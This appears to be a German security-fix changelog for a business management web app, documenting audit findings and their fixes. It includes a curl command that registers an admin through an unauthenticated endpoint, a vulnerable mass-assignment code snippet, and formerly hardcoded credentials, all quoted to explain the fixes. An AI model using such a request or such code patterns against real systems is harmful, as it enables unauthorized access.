**Verifikation:** Beide Compose-Dateien parsen; `docker-compose.yml` führt jetzt
`mongodb`, `backend`, `frontend`, keine aktiven `nginx`-Verweise mehr. Reine
Infrastruktur-/Dokumentationsänderung — Anwendungscode unberührt.

> `nginx/nginx.conf.docker-compose-only` bleibt liegen. Sie wird von
> `docker-compose.prod.yml` (ebenfalls unbrauchbar, §8) und `README-Docker.md`
> noch erwähnt; ohne den Service ist sie inert.

---

### Registrierung nur noch durch Admins (Audit-Befund #1) – 2026-09-09

**Problem.** `POST /api/auth/register` war **unauthentifiziert** und übernahm
`role` aus dem Request (`models/user.py::UserCreate.role`). Das Login-Formular
bot dafür sogar ein Auswahlfeld „Rolle: Mitarbeiter / Administrator". Ein
einziger Aufruf genügte damit für Vollzugriff:

```
curl -X POST https://<domain>/api/auth/register \
  -d '{"email":"x@y.de","password":"a","role":"admin"}'
```

Auf dem Demo-Server unter öffentlicher Domain heißt das: Kundendaten,
Rechnungen, E-Mail-Versand im Firmennamen und `POST /settings/reset-database`
standen jedem offen, der die Adresse kannte. Zusätzlich gab es keinerlei
Passwortregel — `password: str`, leer erlaubt.

**Fix.**

- `register` verlangt jetzt `Depends(get_current_user)` **und** die Rolle
  `admin` (403 sonst). Die Rolle darf weiter im Request stehen — sie kommt
  aber von einem Admin, der ohnehin jede Rolle vergeben dürfte.
- Neue Konstante `MIN_PASSWORD_LENGTH = 12` in `routes/auth.py`, geprüft mit
  422. Die Länge ist derzeit die einzige Hürde gegen Durchprobieren: es gibt
  weder Rate-Limit noch Sperre nach Fehlversuchen (Audit #23) und keinen Weg,
  ein Passwort selbst zu ändern (Audit #3).
- **Henne-Ei gelöst** durch `backend/scripts/create_admin.py`: legt genau dann
  einen Admin an, wenn es noch keinen gibt. Existiert einer, bricht es ab und
  ändert nichts — insbesondere setzt es **kein Passwort zurück**, sonst wäre
  es eine Hintertür. Passwort kommt aus `ADMIN_PASSWORD` oder per `getpass`,
  **nie** als Kommandozeilenargument (das stünde in der Prozessliste).
- Das Login-Formular kennt nur noch „Anmelden". Der Umschalter, das
  Rollen-Dropdown und der Selbstregistrierungs-Zweig sind raus; stattdessen
  ein Hinweis, dass der Administrator Zugänge anlegt.

**Unverändert:** `EmployeesPage.js` legt Mitarbeiter weiter über denselben
Endpunkt an — die Seite ist admin-only und schickt den Token mit.

**Betroffene Dateien:** `backend/routes/auth.py`,
`backend/scripts/create_admin.py` (neu), `backend/tests/test_register_admin_only.py`
(neu), `frontend/src/components/LoginForm.js`,
`backend/tests/test_folder_visibility_iter124.py` (registriert jetzt mit
Admin-Token), `backend/tests/test_product_templates.py` (längeres Testpasswort).

**Verifikation.** Frontend `npx craco build` → „Compiled successfully";
`eslint --config eslint.undefcheck.mjs` sauber. Backend: Route-Objekt der App
geprüft, `/api/auth/register` trägt `get_current_user`. `create_admin.py`
importiert und `--help` läuft; Rechteobjekt setzt alle 28 Flags.
**Die Integrationstests konnten nicht laufen** — der MongoDB-Dienst ist auf
diesem Rechner deaktiviert und Docker ist nicht installiert.
`backend/tests/test_register_admin_only.py` deckt 401 / 403 / 422 / 200 ab und
ist gegen ein laufendes Backend nachzuholen.

---

### PostHog und Google Fonts raus (Audit-Befund #19) – 2026-09-09

**Problem.** Zwei Drittanbieter wurden **vor der Anmeldung und ohne
Einwilligung** kontaktiert, beide mit Sitz in den USA:

- **PostHog** (`frontend/public/index.html`): 66 Zeilen Loader-Snippet aus der
  Emergent-Vorlage, Projektschlüssel im Klartext. Lud bei jedem Seitenaufruf
  ein Script von `us-assets.i.posthog.com`, vergab eine Besucher-ID und meldete
  per Autocapture `$pageview` mit `$current_url` (also Pfade wie
  `/customers/<uuid>`), Klick-Elementtexte (in Tabellen stehen dort Kunden- und
  Ansprechpartnernamen), IP und User-Agent an `us.i.posthog.com`. Es gab kein
  Consent-Banner. Der Betreiber hat den Code nie bewusst eingerichtet.
- **Google Fonts** (`frontend/src/App.css`): `@import` von
  `fonts.googleapis.com` übertrug die IP-Adresse jedes Nutzers an Google
  (LG München I, 3 O 17493/20).

Nebenbei stand damit die eigene Datenschutzerklärung falsch da: Abschnitt 6
nennt ausschließlich „technisch notwendige Cookies", während PostHog eine
Tracking-ID setzte.

**Fix.**

- PostHog-Block ersatzlos entfernt. Keine Importe im Anwendungscode, kein
  npm-Paket — die Löschung betrifft nur diese eine Datei.
- Inter wird jetzt **lokal ausgeliefert**: die Variable Font (ein File deckt
  300–700 ab) in den beiden Subsets, die diese Anwendung braucht —
  `latin` (48 KB) und `latin-ext` (85 KB). Das zweite ist nicht optional: die
  Belegsprachen umfassen Türkisch (`models/enums.py::BusinessLanguage`), und
  `ş ğ ı İ` liegen dort. Cyrillic, Greek und Vietnamese sind bewusst nicht
  dabei. Lizenz (SIL OFL 1.1) liegt daneben.

> **Warum keine npm-Abhängigkeit (`@fontsource/inter`)?** Auf diesem Rechner
> ist nur npm installiert, kein yarn. Ein `npm install` hätte die
> `package-lock.json` aktualisiert, nicht die `yarn.lock` — und der
> Frontend-Dockerfile baut mit `yarn --frozen-lockfile`. Der Build wäre damit
> gebrochen. Zwei .woff2-Dateien im Repo brauchen keinen Paketmanager und
> keine Lockfile-Pflege.

**Betroffene Dateien:** `frontend/public/index.html` (66 Zeilen entfernt),
`frontend/src/App.css` (`@import` → zwei `@font-face`),
`frontend/src/fonts/inter-latin.woff2`, `frontend/src/fonts/inter-latin-ext.woff2`,
`frontend/src/fonts/LICENSE` (alle neu).

**Verifikation.** `npx craco build` → „Compiled successfully". Im
ausgelieferten Build (`index.html`, `static/css/*.css`, `static/js/*.js`)
**kein einziger** Treffer mehr auf `posthog`, `fonts.googleapis` oder
`fonts.gstatic`; einziger Treffer ist der erklärende Kommentar in der
`.css.map`. Die Schriften werden als `/static/media/inter-*.woff2` vom eigenen
Server ausgeliefert. Zeichenabdeckung mit fontTools geprüft: `äöüÄÖÜß€`
und `şŞğĞıİçÇ` vollständig.

**Offen (nicht Teil dieses Commits).** Die Datenschutzerklärung nennt weiterhin
keine Auftragsverarbeiter. Resend (E-Mail, USA) und Make.com (Transport- und
Preiskalkulation, EU) sind weiter im Einsatz und gehören dort benannt — das
sind Angaben, die der Betreiber selbst treffen muss (AV-Verträge,
Speicherorte). Siehe AUDIT.md §C.6.

---

### Dev-Compose entschärft, tote Prod-Datei entfernt (Audit-Befund #21) – 2026-09-09

**Problem.** `docker-compose.yml` war die schwächste Stelle der Konfiguration:

- **Mongo auf `0.0.0.0:27017`** mit dem fest eingetragenen Passwort
  `business_central_2024`, Backend auf `0.0.0.0:8001`. Im Firmennetz oder
  Café-WLAN war die Entwicklungsdatenbank damit für jeden im selben Netz offen.
- **`JWT_SECRET=your-production-jwt-secret-change-this`** fest in der Datei.
  Ein bekanntes Signaturgeheimnis heißt: wer die API erreicht, stellt sich
  selbst einen Token für einen beliebigen Nutzer aus — Anmeldung überflüssig.
- `mongodb/init/init-business-central.js` legte beim ersten Start einen
  **zweiten DB-Benutzer** `business_central_user` mit Repo-Passwort an. Benutzt
  hat ihn nie jemand: die Anwendung verbindet sich als `admin`.
- `docker-compose.prod.yml` verwies auf `backend/Dockerfile.prod`,
  `frontend/Dockerfile.prod`, `nginx/nginx.prod.conf` und `./backup/` — **keines
  davon existiert**. Die Datei war nicht startbar, wurde aber in
  `README-Docker.md` zweimal als Produktionsweg empfohlen.

**Fix.**

- Alle drei Ports hängen an `127.0.0.1`. Mongo bleibt veröffentlicht, damit
  Compass und `mongosh` weiter drankommen, aber nur vom eigenen Rechner.
- `MONGO_PASSWORD` und `JWT_SECRET` sind **Pflichtvariablen** (`${VAR:?…}`) —
  dasselbe Muster, das der Server-Stack schon nutzt. Ohne `.env` startet der
  Stack nicht. Neu: `.env.example` im Root (Compose liest `.env` dort
  automatisch) plus `!.env.example` in der `.gitignore`, analog zur
  bestehenden Ausnahme für `deploy/server.env.example`.
- Der ungenutzte DB-Benutzer ist raus.
- `docker-compose.prod.yml` gelöscht.

> **Falle bei bestehenden Volumes.** `MONGO_INITDB_ROOT_PASSWORD` wirkt nur beim
> allerersten Start; danach steckt das Passwort in `mongodb_data`. Wer schon
> einen Stack laufen hatte, trägt in die `.env` das **bisherige** Passwort ein
> (`business_central_2024`) — sonst schlägt die Anmeldung an der DB fehl. Ein
> neues Passwort erzwingt ein Neuaufsetzen des Volumes, also Datenverlust
> lokal. Steht so in `.env.example` und in CLAUDE.md §8.

**Betroffene Dateien:** `docker-compose.yml`, `.env.example` (neu),
`.gitignore`, `mongodb/init/init-business-central.js`,
`docker-compose.prod.yml` (gelöscht), `README-Docker.md`, `CLAUDE.md` (§8),
`deploy/README-Server.md`, `docker-compose.server.yml` (nur Kommentar).

`README-Docker.md` enthielt das Mongo-Passwort zusätzlich siebenmal im
Klartext in Beispielbefehlen; die lesen jetzt `$MONGO_PASSWORD` aus der `.env`.
Die dort dokumentierten Variablennamen (`MONGO_ROOT_PASSWORD`,
`MONGO_ROOT_USERNAME`, `MONGO_DATABASE`) passten ohnehin zu keiner
Compose-Datei und sind korrigiert.

**Verifikation.** Beide Compose-Dateien parsen; Ports und Variablen gegengelesen.
Abgleich per Skript: die einzigen `${…}`-Variablen in `docker-compose.yml` sind
`MONGO_PASSWORD` und `JWT_SECRET`, beide Pflicht und beide in `.env.example`
vorhanden. `.env.example` wird versioniert, eine echte `.env` bleibt ignoriert
(mit `git add --dry-run` gegengeprüft). Init-Skript mit `node --check` geprüft.
Kein Treffer mehr auf `business_central_2024` außerhalb der Historien-Notizen.
**Nicht ausgeführt:** `docker compose config` und ein echter Start — auf diesem
Rechner ist Docker nicht installiert.

---

### CORS kommt aus der Umgebung statt aus dem Code (Audit-Befund #24) – 2026-09-09

**Problem.** `backend/server.py` hatte `allow_origins=["*"]`, `allow_methods=["*"]`
und `allow_headers=["*"]` **fest verdrahtet** — mit dem Kommentar „always allow
all origins for deployment compatibility". Gleichzeitig setzte
`docker-compose.yml` sorgfältig ein `CORS_ORIGINS=http://localhost:3000,…`, das
**nie gelesen wurde**. Die Konfiguration war reine Dekoration.

Wegen `allow_credentials=False` war das kein CSRF-Hebel — Cookies gibt es nicht,
der Token liegt im `localStorage`. Die Wirkung war trotzdem real: **jede
beliebige Website** durfte im Browser eines Nutzers die API ansprechen und die
Antworten auslesen, sobald sie an einen Token kam. Und ein Betreiber, der die
Variable setzte, hielt sich für abgesichert, ohne es zu sein.

**Fix.** `_parse_cors_origins()` liest `CORS_ORIGINS` (kommagetrennt).

| Fall | Verhalten |
|---|---|
| Variable gesetzt | genau diese Herkünfte, Logzeile „CORS erlaubt: …" |
| leer / nicht gesetzt | `http://localhost:3000` (Dev-Frontend), Logzeile |
| `*` ausdrücklich gesetzt | weiterhin möglich, aber mit Warnung im Log |

Zusätzlich eingeschränkt auf das, was die Anwendung wirklich benutzt: Methoden
`GET/POST/PUT/PATCH/DELETE` (im Backend gezählt: 123 GET, 99 POST, 50 PUT,
35 DELETE, 1 PATCH; OPTIONS beantwortet die Middleware selbst) und die Header
`Authorization` und `Content-Type` (mehr schickt das Frontend nicht).

Neu ist `expose_headers` für `Content-Disposition`, `X-EInvoice-Status` und
`X-EInvoice-Errors`. **Heute liest die niemand** — die Beleg-PDFs gehen über
einen neuen Tab, nicht über XHR (§7). Ohne die Zeile wären sie für JavaScript
aber unsichtbar, und wer den ZUGFeRD-Status künftig per `fetch` auswerten will,
bekäme kommentarlos nichts zurück.

> **Im Server-Stack bleibt `CORS_ORIGINS` leer.** Caddy liefert Frontend und API
> unter derselben Domain aus, jeder Aufruf ist gleichen Ursprungs und es
> entsteht gar kein Preflight. Die Variable ist trotzdem neu durchgereicht
> (`docker-compose.server.yml`, `deploy/server.env.example`), sonst gäbe es
> keinen Weg, sie zu setzen, falls das Frontend je woanders läuft.

**Betroffene Dateien:** `backend/server.py`, `backend/tests/test_cors_config.py`
(neu), `docker-compose.server.yml`, `deploy/server.env.example`, `CLAUDE.md`
(§7), `deploy/README-Server.md`.

**Verifikation.** `pytest tests/test_cors_config.py` → **10 passed**. Der Test
liest die Optionen der tatsächlich registrierten Middleware, nicht den
Quelltext. Zusätzlich am ASGI-Objekt durchgespielt (mit
`CORS_ORIGINS=https://wawi.example.de`):

| Anfrage | Ergebnis |
|---|---|
| Preflight erlaubter Origin | 200, `Allow-Origin: https://wawi.example.de` |
| Preflight fremder Origin | 400, kein `Allow-Origin` |
| Preflight Methode `TRACE` | 400 |
| `GET /health` mit fremdem Origin | 200, **kein** `Allow-Origin` — der Browser lässt das Auslesen nicht zu |

`pytest tests/ --collect-only` sammelt weiterhin 1124 Tests ohne Importfehler.

---

### Login gebremst, Zeitorakel geschlossen (Audit-Befund #23) – 2026-09-09

**Problem.** `POST /auth/login` hatte keinerlei Bremse: kein Limit, keine Sperre
nach Fehlversuchen, kein Lockout — weder im Backend noch in Caddy. Wer eine
Mitarbeiteradresse kannte, konnte Passwörter unbegrenzt durchprobieren. Dazu
zwei Nebenwirkungen:

- **Zeitorakel:** `if not user or not verify_password(...)` schnitt bei
  unbekannter Adresse kurz. bcrypt lief also nur für existierende Konten. Die
  Fehlermeldung war zwar für beide Fälle gleich, die Antwortzeit nicht:
  **≈191 ms gegen ≈0 ms** (gemessen, Kostenfaktor 12).
- Ein per `is_active: false` deaktivierter Mitarbeiter konnte sich weiter
  anmelden — das Feld wurde nirgends gelesen.

**Fix.** Neues Modul `routes/helpers/rate_limit.py` mit einem gleitenden
Zeitfenster: **10 Fehlversuche je 15 Minuten**, gezählt in zwei Dimensionen.

| Zähler | wogegen |
|---|---|
| je Herkunfts-IP | ein Angreifer, der viele Konten durchgeht |
| je E-Mail-Adresse (kleingeschrieben) | verteiltes Raten auf **ein** Konto, bei dem die IP-Zähler nie anschlagen |

Darüber 429 mit `Retry-After`. Gezählt werden **nur Fehlversuche**; eine
erfolgreiche Anmeldung räumt beide Zähler ab, der normale Betrieb läuft also
nie in die Sperre. Bei unbekannter Adresse prüft der Endpunkt jetzt gegen einen
Dummy-Hash, damit bcrypt in beiden Fällen läuft. `is_active` wird beim Login
geprüft.

> **Bewusst ohne Zusatzbibliothek.** `slowapi` wäre der übliche Griff, bringt
> aber `limits` und eine optionale Redis-Anbindung mit. Hier läuft genau ein
> uvicorn-Prozess, es geht um einen einzigen Endpunkt — und entscheidend: die
> Bibliothek ist auf diesem Rechner nicht installierbar geprüft worden, ein
> eigener Zähler dagegen vollständig offline testbar. Ungetesteten
> Sicherheitscode auszuliefern wäre schlechter als 60 Zeilen selbst zu schreiben.

**Zwei Fallen, die daran hängen:**

- **Hinter Caddy steht in `request.client` der Proxy.** Ohne Korrektur zählten
  alle Nutzer in einen Topf, und ein einziger Angreifer hätte das ganze Haus
  ausgesperrt. Das `Dockerfile` startet uvicorn deshalb mit `--proxy-headers
  --forwarded-allow-ips=*`; `client_ip()` fällt zusätzlich auf den linkesten
  `X-Forwarded-For`-Eintrag zurück. Das `*` ist nur richtig, solange das
  Backend keinen veröffentlichten Port hat und ausschließlich über Caddy
  erreichbar ist (so ist `docker-compose.server.yml` gebaut).
- **Die Zähler leben im Prozess.** `--workers 1` ist damit keine Stilfrage mehr:
  mit mehreren Workern hätte jeder seinen eigenen Zähler und das Limit
  vervielfachte sich. Ein Neustart setzt sie zurück.

**Warum 10 und nicht 5:** Es gibt **keinen** Weg, ein Passwort selbst
zurücksetzen zu lassen, und auch kein Admin kann eines setzen (AUDIT.md #3, noch
offen). Wer sich aussperrt, käme ohne Datenbankzugriff nicht wieder hinein. Zehn
Versuche decken Vertipper reichlich ab und bremsen Durchprobieren trotzdem auf
unter 1.000 Versuche pro Tag und Adresse. Der Preis der Konto-Sperre: wer eine
Adresse kennt, kann sie 15 Minuten blockieren — das trifft ein Konto, nicht den
Dienst, und heilt von selbst.

**Betroffene Dateien:** `backend/routes/helpers/rate_limit.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/auth.py`,
`backend/Dockerfile`, `backend/tests/test_login_rate_limit.py` (neu),
`CLAUDE.md` (§5.8), `AUDIT.md` (Statusblock).

**Verifikation.** `pytest tests/test_login_rate_limit.py` → **15 passed**, ohne
Datenbank und ohne Wartezeiten (die Uhr wird injiziert). Abgedeckt: Grenze,
gleitendes Fenster, Trennung der Schlüssel, Zurücksetzen bei Erfolg, gestaffelte
Versuche laufen nie in die Sperre, Speicher wächst nicht unbegrenzt,
IP-Ermittlung mit und ohne `X-Forwarded-For`. Der 429-Fall ist auch am Endpunkt
geprüft — die Sperre greift **vor** dem Datenbankzugriff, ein Angreifer kommt
also gar nicht erst bis zur Datenbank. Zeitangleich gemessen: 191,3 ms gegen
191,4 ms (vorher ≈191 gegen ≈0). Die `CMD`-Zeile des Dockerfiles als JSON
gegengelesen.

> Ein Testlauf deckte eine echte Schwäche der ersten Fassung auf: abgelaufene
> Einträge wurden nur aufgeräumt, wenn genau ihr Schlüssel wieder angefasst
> wurde — eine IP, die einmal danebengriff und nie wiederkam, wäre für immer
> im Speicher geblieben. `_prune` verwirft jetzt alles, dessen jüngster Eintrag
> aus dem Fenster gelaufen ist.

---

### Rechte werden serverseitig geprüft (Audit-Befund #3) – 2026-09-09

**Problem.** `UserPermissions` (`models/user.py`) führt 28 Flags. **Kein
einziger Endpunkt hat je eines davon gelesen** — null Treffer für `can_view_`,
`can_edit_`, `can_create_`, `can_delete_` in `backend/routes/`. Die Rechte
wirkten ausschließlich im Frontend, und dort nur als *Routenfilter*
(`ProtectedRoute` → `canViewModule`): sie blendeten Seiten aus. Wer die Adresse
eines Endpunkts kannte, kam an allem vorbei. Ein „eingeschränkter" Mitarbeiter
konnte Rechnungen stornieren, Lagerbestand löschen und Geschäftsregeln ändern.

Dazu hatte `is_active` **überhaupt keine Wirkung**: „Mitarbeiter deaktivieren"
setzte ein Feld, das niemand las. Der Betroffene arbeitete weiter, und ein Weg,
sein Passwort zu ändern, existierte auch nicht — `UserUpdate` kennt kein
Passwortfeld, und die Profilseite zeigte nur einen Erfolgs-Toast, **ohne
irgendetwas zu senden**.

**Fix.** Neues `routes/helpers/permissions.py`, eingehängt als Wächter **je
Router** in `main_router.py`.

| Methode | Handlung | Flag |
|---|---|---|
| GET/HEAD | view | `can_view_<modul>` |
| POST auf eine Sammlung (`/sales-quotes`) | create | `can_create_<modul>` |
| POST auf eine Ressource (`/sales-quotes/{id}/approve`) | edit | `can_edit_<modul>` |
| PUT/PATCH | edit | `can_edit_<modul>` |
| DELETE | delete | `can_delete_<modul>` |

> **Warum am Router und nicht an 310 Endpunkten.** Nicht nur wegen des
> kleineren Eingriffs: eine **neue Route ist damit automatisch geschützt**,
> statt darauf zu bauen, dass niemand die Dekoration vergisst. Genau dieses
> Vergessen ist die Fehlerart, die solche Löcher erzeugt.

Der Unterschied bei POST hängt daran, ob nach dem letzten Pfadparameter noch
ein Segment folgt. Dafür braucht der Wächter die **Pfadvorlage**
(`/sales-quotes/{id}/approve`), nicht den konkreten Pfad — sonst wäre
`/sales-quotes/abc/approve` nicht von einer Neuanlage zu unterscheiden. Dass
`request.scope["route"]` in einer Router-Dependency schon steht, ist eigens
getestet.

Weitere Festlegungen:

- **`stock` und `settings` kennen nur view und edit** (so das Modell); alles
  Schreibende fällt dort auf `can_edit_*` zusammen.
- **`invoices.py` führt zwei Module.** `commission_resolver` schickt alles unter
  `/commission…` auf `commissions`, der Rest bleibt `accounting`.
- **Ohne Wächter bleiben** `auth` (der Login muss öffentlich sein; Registrierung
  und Nutzerverwaltung prüfen selbst auf Admin) und `dashboard`
  (modulübergreifende Kennzahlen — ein einzelnes Modulrecht passt darauf nicht).
- Fehlt das Rechteobjekt ganz, gilt dieselbe Regel wie im Frontend: lesen ja,
  schreiben nein.

Dazu: `get_current_user` prüft `is_active` (deaktivierte Zugänge fliegen sofort
raus, auch mit gültigem Token), neu `POST /auth/change-password` (selbst, mit
aktuellem Passwort) und `POST /users/{id}/set-password` (Admin). Der
Admin-Reset ist keine Bequemlichkeit: es gibt kein Zurücksetzen per E-Mail, und
ohne ihn käme ein Mitarbeiter, der sein Passwort vergisst, nur durch Löschen und
Neuanlage wieder hinein — und verlöre die Zuordnung aller Belege auf seine ID.
Die Profilseite sendet jetzt tatsächlich.

> **Die Migration ist Pflicht, nicht optional.**
> `python -m backend.scripts.migrate_user_permissions --apply`. Die alte
> Registrierung vergab als Vorgabe **nur** die `can_view_*`-Flags; bei
> praktisch jedem bestehenden Mitarbeiter stehen create/edit/delete auf
> `false`. Ohne den Lauf wären am Tag der Umstellung alle Mitarbeiter
> schlagartig Nur-Lese-Nutzer — niemand könnte mehr ein Angebot anlegen.
> Das Skript stellt den **bisherigen tatsächlichen** Zugriff her: wer ein Modul
> sehen darf, darf darin auch arbeiten. Genau so war es bis heute, nur
> ungeprüft. Einschränken ist danach eine kaufmännische Entscheidung und gehört
> in die Oberfläche, nicht in ein Migrationsskript. Standardlauf ist ein
> Probelauf, `--apply` schreibt; idempotent.

**Betroffene Dateien:** `backend/routes/helpers/permissions.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/helpers/auth.py`,
`backend/routes/main_router.py`, `backend/routes/auth.py`,
`backend/scripts/migrate_user_permissions.py` (neu),
`backend/tests/test_permissions.py` (neu),
`frontend/src/components/settings/ProfilePage.js`, `CLAUDE.md` (§5.8),
`AUDIT.md` (Statusblock).

**Verifikation.** `pytest tests/test_permissions.py` → **29 passed**, ohne
Datenbank. Der Wachdienst läuft dabei an einer Mini-App durch alle vier
Handlungen; geprüft ist insbesondere, dass „sehen dürfen" **kein** Schreiben
erlaubt und dass die Pfadvorlage zur Verfügung steht. Über die echte App:
**310 API-Routen, exakt eine ohne Zugriffsprüfung — `POST /api/auth/login`**,
und das ist Absicht. Ein Test hält das fest, ein zweiter prüft je Modul
stichprobenartig, dass der Wächter wirklich hängt. Migrationslogik
durchgespielt: ohne Rechteobjekt → alle 28 Flags; typischer Bestand (nur view)
→ 20 Flags ergänzt; ein Mitarbeiter, der nur den Verkauf sieht, bekommt den
Verkauf voll und die Buchhaltung bleibt zu; zweiter Lauf ändert nichts.
Frontend `npx craco build` → „Compiled successfully", `undefcheck` sauber.
Gesamtsammlung 1168 Tests ohne Importfehler.

**Nicht geprüft:** die ~1.100 Integrationstests und ein echter Klickdurchlauf —
auf diesem Rechner läuft weder MongoDB noch Docker. Nach dem Deploy gehört ein
Durchgang mit einem *eingeschränkten* Testkonto dazu; die Zuordnung
Modul → Router ist die Stelle, an der ein Fehler auffiele.

---

### Integrationslauf gegen Docker: IP-Sperre entschärft (Nachtrag zu #23) – 2026-09-09

Sobald MongoDB und Docker verfügbar waren, sind die Fixes #1, #3, #19, #21, #23
und #24 gegen eine **laufende** API nachgeprüft worden — auf Port 8010 aus dem
Worktree, gegen eine eigene Datenbank `wawi_audit_test`, damit der vorhandene
Bestand unberührt bleibt. Als Vergleichsbasis lief der **alte** Stand aus dem
Haupt-Checkout auf Port 8011 gegen `wawi_audit_base`.

**Dabei ist ein echter Defekt aufgefallen**, den die Unit-Tests nicht zeigen
konnten: Im ersten Volllauf liefen **305 Anfragen in ein 429**, und 738 Tests
brachen ab. Ursache war nicht die Kontogrenze, sondern die **IP-Grenze**:

- Beide Zähler standen auf 10 Fehlversuchen je 15 Minuten.
- Alle Testmodule sprechen von `127.0.0.1` — also aus **einem** IP-Eimer.
- Nach zehn Fehlversuchen war dieser Eimer voll, und ab da wurde **jede**
  Anmeldung abgewiesen, auch die mit richtigem Passwort. Geräumt wird der
  Zähler nämlich erst bei einer *erfolgreichen* Anmeldung — und genau die ließ
  die Sperre nicht mehr durch. Die Sperre hielt sich damit selbst am Leben.

Das ist kein Testartefakt: Hinter einer öffentlichen IP sitzt in aller Regel
ein ganzes Büro (NAT). Zehn Vertipper quer durch die Belegschaft hätten alle
Mitarbeiter für 15 Minuten ausgesperrt — ein selbst gebauter Denial of Service.

**Korrektur.** Die Grenzen sind getrennt und einstellbar:

| Zähler | Vorgabe | Umgebungsvariable |
|---|---|---|
| je Konto | 10 / 15 min | `LOGIN_MAX_FAILURES_ACCOUNT` |
| je IP | **50** / 15 min | `LOGIN_MAX_FAILURES_IP` |
| Fenster | 900 s | `LOGIN_FAILURE_WINDOW_SECONDS` |

Die Kontogrenze bleibt die eigentliche Verteidigung; die IP-Grenze ist nur noch
der Auffangschutz gegen einen Angreifer, der viele Konten durchprobiert.

**Zweiter Fund: die Testzugangsdaten.** Der erste Vergleich war wertlos, weil
**73 Dateien** unter `backend/tests/` das Passwort `admin123` fest verdrahten,
statt `TEST_ADMIN_PASSWORD` zu lesen. Auf einer frischen Datenbank scheiterten
damit die ersten zehn Anmeldungen, was wiederum die Kontosperre auslöste. Auf
einer frischen Datenbank lässt sich ein solches Konto seit der 12-Zeichen-Regel
(#1) auch nicht mehr über die API anlegen — der Hash muss direkt gesetzt oder
die Tests müssen umgestellt werden. Ein **bestehender** Zugang bleibt unberührt,
Anmeldungen werden nicht auf Länge geprüft.

**Ergebnis des Vergleichs** (beide gegen leere Datenbanken, identische Auswahl):

| | alter Stand | neuer Stand |
|---|---|---|
| bestanden | 784 | 762 |
| fehlgeschlagen | 179 | 178 |
| Fehler | 32 | 31 |
| übersprungen | 116 | 139 |

Der Fehlerstand ist auf einer leeren Datenbank hoch, weil diese Suiten
vorhandene Daten und teils feste IDs voraussetzen — das gilt für **beide**
Stände gleichermaßen. Entscheidend ist der Unterschied: **genau zwei** Tests
scheitern nur im neuen Stand, und beide aus Datenmangel, nicht wegen der
Rechteprüfung (`test_get_credit_notes_list` meldet „No test credit notes found"
bei Status **200**; der zweite besteht einzeln). Vier Tests laufen im neuen
Stand sogar wieder durch. Im Serverlog: 3.140 × 200, **kein einziges 429**, und
die 14 Ablehnungen mit 403 stammen sämtlich aus den Ordner-Besitztests, die
genau das erwarten.

**Zusätzlich end-to-end nachgewiesen** (26 Prüfungen gegen die laufende API):
Registrierung ohne Token 401 und als Mitarbeiter 403; ein Mitarbeiter mit nur
`can_view_sales` liest Angebote, darf sie aber weder anlegen noch löschen und
sieht Buchhaltung, Stammdaten und Geschäftsregeln nicht; Deaktivieren entwertet
den bestehenden Token sofort; Passwortwechsel und Admin-Reset funktionieren
samt Ablehnung des falschen alten und des zu kurzen neuen Passworts; die
Login-Sperre greift beim 11. Fehlversuch mit `Retry-After`; CORS liefert
fremden Herkünften keinen `Allow-Origin`. `create_admin.py` ist zweimal
gelaufen — Anlage und „nichts zu tun".

> Die Kontosperre gilt **IP-übergreifend**, das ist Absicht: sonst genügte ein
> Wechsel der Adresse, um weiterzuraten. Der Preis ist, dass ein bekannter
> Kontoname 15 Minuten blockierbar bleibt.

**Betroffene Dateien:** `backend/routes/helpers/rate_limit.py`,
`backend/routes/helpers/__init__.py`, `backend/tests/test_login_rate_limit.py`,
`CLAUDE.md` (§5.8).

---

### Feldfilter für die PUT-Endpunkte (Audit-Befund #4) – 2026-09-09

**Problem.** Mehrere Endpunkte nahmen den Rumpf als rohes `dict` und schrieben
ihn unverändert per `$set`:

```python
async def update_invoice(invoice_id: str, invoice_data: dict, ...):
    await db.invoices.update_one({"id": invoice_id}, {"$set": invoice_data})
```

Damit war **jedes** Feld beschreibbar. Ein Mitarbeiter konnte `invoice_number`
fälschen, `status: "paid"` am Zahlungsweg vorbei setzen, mit
`datev_exported_at` einen Beleg aus dem Buchungsstapel verstecken (oder ihn
doppelt exportieren lassen), per `id` eine Rechnung unauffindbar machen oder
ein Angebot mit `approved: true` ohne Freigabe in die Bestellung schicken —
`convert-to-purchase-order` lässt genau `approved` und `ordered` durch.

Betroffen: `PUT /invoices/{id}`, `PUT /sales-quotes/{id}`,
`PUT /order-confirmations/{id}`, `PUT /product-settings`,
`POST /articles/{id}/add-variant`.

**Fix.** Neues `routes/helpers/updates.py`. Die erlaubten Felder entstehen als
**Modellfelder minus Sperrliste** — so ist ein neu ergänztes Feld automatisch
bearbeitbar, und der sicherheitsrelevante Teil steht kurz und explizit da.
`datev_exported_at` gibt es im Modell gar nicht und fällt damit ohne eigene
Regel heraus.

> **Gefiltert, nicht abgelehnt.** Die Oberfläche schickt an mehreren Stellen das
> *ganze* Objekt zurück (`{...quote, items, ...totals}` in `AddPositionModal`,
> `ApprovalModal`, den Detailseiten). Ein 422 auf unbekannte Felder hätte das
> Bearbeiten sofort gebrochen. Für die Sicherheit macht es keinen Unterschied:
> was nicht auf der Liste steht, erreicht das `$set` nicht.

Dazu ein Statuswächter für Angebote: der Wechsel **in** `approved`, `ordered`
oder `merged` ist per PUT gesperrt (409). Bewusst nur der *Wechsel* — die
Detailseite schickt den unveränderten aktuellen Status mit, ein freigegebenes
Angebot muss weiter bearbeitbar bleiben.

**Vier Tests benutzten genau diese Lücke als Abkürzung.** Sie setzten die
Freigabe per `PUT {"status": "approved", "approved": True}`, statt
`POST /sales-quotes/{id}/approve` aufzurufen — womit `recalculate_quote_totals`
nie lief. Sie sind auf den vorgesehenen Endpunkt umgestellt. Bei
`test_auslagern_nach_freigabe_ueber_das_ganze_dokument` sind die zwei Schritte
getrennt worden: das Zurückschreiben des ganzen Dokuments erzeugt weiterhin
`stock_picks: None` — die Vorbedingung dieses Regressionstests —, die Freigabe
läuft danach über ihren Endpunkt.

**Betroffene Dateien:** `backend/routes/helpers/updates.py` (neu),
`backend/routes/helpers/__init__.py`, `backend/routes/invoices.py`,
`backend/routes/sales.py`, `backend/routes/settings.py`,
`backend/routes/articles.py`, `backend/tests/test_update_whitelist.py` (neu),
`backend/tests/test_stock_quote_flow.py`,
`backend/tests/test_combine_sales_quotes.py`,
`backend/tests/test_purchase_order_mark_ordered.py`, `AUDIT.md`.

**Verifikation.** `pytest tests/test_update_whitelist.py` → **46 passed**
(ohne Datenbank). Zusätzlich der A/B-Lauf gegen zwei laufende Stände auf
